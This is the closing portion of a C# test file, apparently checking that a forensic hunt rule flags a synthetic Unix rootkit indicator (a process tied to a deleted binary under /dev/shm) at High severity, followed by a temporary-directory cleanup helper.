            GuidedHuntResult rFb = GuidedHuntPack.Evaluate(CreateSyntheticCase("RootkitFallback", fallbackHidden, stagingDel), true);
            GuidedHuntRuleMatch mFb = rFb.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ROOTKIT-001", StringComparison.Ordinal));
            return mFb != null &&
                string.Equals(mFb.Severity, "High", StringComparison.Ordinal) &&
                (mFb.Summary ?? "").IndexOf("977 -> \"/dev/shm/kit/top\" (deleted)", StringComparison.Ordinal) >= 0;
        }

        private static void TryDeleteDir(string path)
        {
            try
            {
                if (!string.IsNullOrEmpty(path) && Directory.Exists(path))
                    Directory.Delete(path, true);
            }
            catch { }
        }
    }
}
#endif
